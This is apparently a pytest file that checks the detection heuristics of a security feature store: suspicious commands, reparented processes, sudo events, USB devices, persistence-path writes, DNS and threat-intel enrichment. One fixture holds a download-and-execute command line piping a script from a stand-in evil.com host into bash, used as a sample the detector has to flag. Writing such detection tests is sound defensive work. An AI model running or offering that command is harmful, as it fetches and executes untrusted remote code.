"""Covers the genuinely subtle event_matcher/entity_extractor/
value_extractor logic per extractor group -- not an exhaustive test of
every one of the 37 registered definitions (most are structurally
identical "does event_type match -> count/distinct by host_id," already
exercised end to end via test_pipeline.py), but every heuristic or
shape-detection choice documented as non-obvious in the extractor
modules themselves.
"""

from __future__ import annotations

from feature_store.registry import get_definition


def _def(name):
    return get_definition(name)


# --- user_activity: dual extraction paths (structured field vs text heuristic) ---

def test_user_process_exec_count_uses_structured_username_field():
    d = _def("user.process_exec_count")
    event = {"event_type": "process_start", "data": {"username": "sohan"}}
    assert d.event_matcher(event)
    assert d.entity_extractor(event) == "sohan"


def test_user_session_open_count_falls_back_to_text_heuristic():
    d = _def("user.session_open_count")
    event = {"event_type": "login_session_open", "data": {"message": "session start for user sohan"}}
    assert d.event_matcher(event)
    assert d.entity_extractor(event) == "sohan"


def test_user_session_open_count_does_not_match_when_no_user_hint():
    d = _def("user.session_open_count")
    event = {"event_type": "login_session_open", "data": {"message": "routine heartbeat"}}
    assert not d.event_matcher(event)


# --- command_execution: suspicious heuristic ---

def test_command_suspicious_count_flags_download_and_execute_pattern():
    d = _def("command.suspicious_count")
    event = {"event_type": "process_start", "data": {"cmdline": ["curl", "http://evil.com/x", "|", "bash"]}}
    assert d.event_matcher(event)


def test_command_suspicious_count_does_not_flag_routine_command():
    d = _def("command.suspicious_count")
    event = {"event_type": "process_start", "data": {"cmdline": ["ls", "-la"]}}
    assert not d.event_matcher(event)


# --- process_chains: reparented (ppid==1) detection ---

def test_reparented_exec_count_matches_ppid_one():
    d = _def("process.reparented_exec_count")
    event = {"event_type": "process_start", "data": {"ppid": 1, "exe": "/bin/x"}}
    assert d.event_matcher(event)


def test_reparented_exec_count_does_not_match_normal_parent():
    d = _def("process.reparented_exec_count")
    event = {"event_type": "process_start", "data": {"ppid": 4821, "exe": "/bin/x"}}
    assert not d.event_matcher(event)


def test_distinct_parent_child_pairs_value_format():
    d = _def("process.distinct_parent_child_pairs")
    event = {"event_type": "process_start", "data": {"ppid": 42, "exe": "/bin/x"}}
    assert d.value_extractor(event) == "42->/bin/x"


# --- privilege_escalation: sudo-specific auth events only ---

def test_privesc_matches_sudo_not_other_processes():
    success = _def("privesc.sudo_success_count")
    sudo_event = {"event_type": "auth_event", "data": {"process": "sudo", "result": "success"}}
    other_event = {"event_type": "auth_event", "data": {"process": "loginwindow", "result": "success"}}
    assert success.event_matcher(sudo_event)
    assert not success.event_matcher(other_event)


def test_privesc_separates_success_and_failure():
    success = _def("privesc.sudo_success_count")
    failure = _def("privesc.sudo_failure_count")
    fail_event = {"event_type": "auth_event", "data": {"process": "sudo", "result": "failure"}}
    assert failure.event_matcher(fail_event)
    assert not success.event_matcher(fail_event)


# --- usb_activity: serial-preferred device identity ---

def test_usb_distinct_devices_prefers_serial_over_name():
    d = _def("usb.distinct_devices")
    with_serial = {"event_type": "usb_device_attach", "data": {"serial_num": "SN123", "name": "Drive A"}}
    assert d.value_extractor(with_serial) == "SN123"


def test_usb_distinct_devices_falls_back_to_name_without_serial():
    d = _def("usb.distinct_devices")
    no_serial = {"event_type": "usb_device_attach", "data": {"serial_num": None, "name": "Mouse"}}
    assert d.value_extractor(no_serial) == "Mouse"


# --- file_activity: persistence-path marker detection ---

def test_persistence_path_write_matches_launchagents():
    d = _def("file.persistence_path_write_count")
    event = {"event_type": "file_created", "data": {"path": "/Users/x/Library/LaunchAgents/com.evil.plist"}}
    assert d.event_matcher(event)


def test_persistence_path_write_does_not_match_unrelated_path():
    d = _def("file.persistence_path_write_count")
    event = {"event_type": "file_created", "data": {"path": "/Users/x/Downloads/notes.txt"}}
    assert not d.event_matcher(event)


def test_persistence_path_write_ignores_deletes():
    d = _def("file.persistence_path_write_count")
    event = {"event_type": "file_deleted", "data": {"path": "/Users/x/Library/LaunchAgents/com.evil.plist"}}
    assert not d.event_matcher(event)  # only creates/modifies count as "writes" here


# --- dns_statistics: source-scoped to zeek ---

def test_dns_query_count_requires_zeek_source():
    d = _def("dns.query_count")
    zeek_event = {"source": "zeek", "event_type": "zeek_dns", "data": {"query": "evil.com"}}
    other_event = {"source": "process_monitor", "event_type": "zeek_dns"}
    assert d.event_matcher(zeek_event)
    assert not d.event_matcher(other_event)


# --- threat_intel: different event envelope, inconclusive exclusion ---

def test_threat_intel_matches_enrichment_result_shape():
    d = _def("threatintel.enrichment_count")
    event = {"indicator": {"type": "ip", "value": "1.2.3.4"}, "overall_score": 90.0, "overall_malicious": True, "inconclusive": False}
    assert d.event_matcher(event)
    assert d.entity_extractor(event) == "ip:1.2.3.4"


def test_threat_intel_excludes_inconclusive_results():
    d = _def("threatintel.enrichment_count")
    event = {"indicator": {"type": "ip", "value": "1.2.3.4"}, "overall_score": 0.0, "overall_malicious": False, "inconclusive": True}
    assert not d.event_matcher(event)


def test_threat_intel_does_not_match_collector_shaped_events():
    d = _def("threatintel.enrichment_count")
    collector_event = {"source": "process_monitor", "event_type": "process_start", "host_id": "h1", "data": {}}
    assert not d.event_matcher(collector_event)


def test_threat_intel_malicious_verdict_requires_overall_malicious_true():
    d = _def("threatintel.malicious_verdict_count")
    clean = {"indicator": {"type": "domain", "value": "example.com"}, "overall_score": 10.0, "overall_malicious": False, "inconclusive": False}
    malicious = {"indicator": {"type": "domain", "value": "evil.com"}, "overall_score": 95.0, "overall_malicious": True, "inconclusive": False}
    assert not d.event_matcher(clean)
    assert d.event_matcher(malicious)


def test_threat_intel_reputation_score_uses_last_value_aggregation():
    from feature_store.models import AggregationType

    d = _def("threatintel.reputation_score")
    assert d.aggregation == AggregationType.LAST_VALUE
    event = {"indicator": {"type": "hash", "value": "abc123"}, "overall_score": 77.5, "overall_malicious": False, "inconclusive": False}
    assert d.value_extractor(event) == 77.5
